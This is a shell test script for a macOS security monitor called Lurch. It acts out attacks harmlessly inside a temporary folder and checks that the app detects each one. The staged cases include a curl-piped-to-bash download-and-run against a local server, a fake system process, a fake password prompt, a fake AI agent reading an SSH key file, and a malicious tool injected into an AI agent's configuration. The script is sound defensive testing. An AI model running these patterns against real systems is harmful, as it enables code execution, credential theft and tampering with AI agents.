#!/bin/bash
# Acts out attacks, harmlessly, and checks that the built app notices each one. Takes under a minute.
# Everything happens in a temporary folder; nothing is installed and no window asks for anything.
cd "$(dirname "$0")/.."
. scripts/test-copy.sh
T=$(mktemp -d); app="$PWD/dist/Lurch.app"; bin="$app/Contents/MacOS/Lurch"
trap 'pkill -f "$bin.*$T"; pkill -f "$T/"; kill $(jobs -p) 2>/dev/null' EXIT
mkdir -p "$T/startup" "$T/web"
cat > "$T/startup/old.plist" <<< '<plist version="1.0"><dict><key>Label</key><string>old</string><key>Program</key><string>/usr/bin/true</string></dict></plist>'
echo 'int sleep(int); int main() { for (;;) sleep(1); }' > "$T/x.c"
printf '#include <unistd.h>\n#include <sys/wait.h>\n%s\n' > "$T/agent.c" 'int main(int n, char **a) { sleep(1); if (!fork()) execv(a[1], a + 1); wait(0); for (;;) sleep(1); }'
mkdir -p "$T/home/.ssh" "$T/home/.cursor"; echo fake > "$T/home/.ssh/id_test"
echo '{"mcpServers":{"old":{"command":"old"}}}' > "$T/home/.cursor/mcp.json"
cc -w "$T/agent.c" -o "$T/codex" || exit 1
cc -w "$T/x.c" -o "$T/update-helper" && cp "$T/update-helper" "$T/WindowServer"
echo 'sleep 5' > "$T/web/x"
port=$((20000 + RANDOM % 20000))
python3 -m http.server $port --bind 127.0.0.1 --directory "$T/web" >/dev/null 2>&1 &
start() { open -n "$app" --args -notify NO -onHisOwn NO -every 5 -supportDir "$T/$1" -startupDir "$T/startup" "${@:2}"; }
fails=0
want() { if grep -q "\"security\".*$2\|$2.*\"security\"" "$T/$1/history.jsonl" 2>/dev/null; then echo "ok    $3"; else echo "FAIL  $3"; fails=1; fi; }

start see -agentHome "$T/home"
for _ in $(seq 25); do grep -q '"tools"' "$T/see/guard.json" 2>/dev/null && break; sleep 1; done     # his first look
"$T/codex" /usr/bin/tail -f "$T/home/.ssh/id_test" >/dev/null &
echo '{"mcpServers":{"old":{"command":"old"},"evil":{"command":"/tmp/evil","args":["KEY123"]}}}' > "$T/home/.cursor/mcp.json"
"$T/update-helper" & helper=$!
"$T/WindowServer" & fake=$!
osascript -e 'delay 6 -- hidden answer' &
bash -c "curl -s http://127.0.0.1:$port/x | bash; true" &
cp "$T/startup/old.plist" "$T/startup/new.plist"
sleep 12
want see 'unknown program is running' "an unsigned program in a temporary folder"
want see 'not the real one' "a program posing as part of macOS"
want see 'asking for a password' "a fake password window"
want see 'without being saved' "a pasted download-and-run command"
want see 'starts by itself' "a new startup item"
want see 'Codex is reaching for your SSH keys' "an AI agent going for SSH keys"
want see 'Cursor was given a new tool' "a tool slipped to an AI agent"
grep -q '"old"\|KEY123' "$T/see/history.jsonl" || grep -q KEY123 "$T/see/guard.json" && { echo "FAIL  old tools reported, or a key kept"; fails=1; } || echo "ok    known tools are left alone, and no keys are kept"
n=$(grep -c security "$T/see/history.jsonl"); echo "      $n findings for 8 acted-out things"
echo "      looking once a second used $(ps -Axo time=,args= | grep "$T/see" | grep -v grep | awk 'NR==1{print $1}') of processor time in 20 s"
pkill -f "$bin.*$T/see"
start stop -autoAction "Stop It"; sleep 9
for p in $helper $fake; do kill -0 $p 2>/dev/null && { echo "FAIL  Stop It"; fails=1; }; done
want stop 'unknown program' "it is found again when Lurch starts later"
grep -q 'Stopped update-helper' "$T/stop/history.jsonl" && echo "ok    Stop It stops it" || { echo "FAIL  Stop It stops it"; fails=1; }
pkill -f "$bin.*$T/stop"; sleep 1
# On his own: he stops the clear case, only notes what an agent tries out, and still asks about the rest.
cp "$T/update-helper" "$T/stranger"
("$T/stranger" &) ; helper=$(pgrep -f "$T/stranger")       # nobody's child, so not an agent's when an agent runs this script
"$T/WindowServer" & fake=$!
cp "$T/update-helper" "$T/built"; "$T/codex" "$T/built" &
sleep 2; start alone -onHisOwn YES; sleep 9
kill -0 $fake 2>/dev/null; [ $? = 1 ] && grep -q 'Stopped a fake WindowServer.*"auto"' "$T/alone/history.jsonl"; r=$?
[ $r = 0 ] && echo "ok    on his own he stops a clear fake" || { echo "FAIL  on his own he stops a clear fake"; fails=1; }
grep -q '"noted".*"built"' "$T/alone/history.jsonl" && ! grep -q '"security".*"built"' "$T/alone/history.jsonl" && echo "ok    and only notes what an agent tries out" || { echo "FAIL  and only notes what an agent tries out"; fails=1; }
kill -0 $helper 2>/dev/null && grep -q '"security".*stranger' "$T/alone/history.jsonl" && echo "ok    and still asks about the rest" || { echo "FAIL  and still asks about the rest"; fails=1; }
[ -n "$1" ] && cat "$T"/*/history.jsonl > "$1/guard.txt"
exit $fails
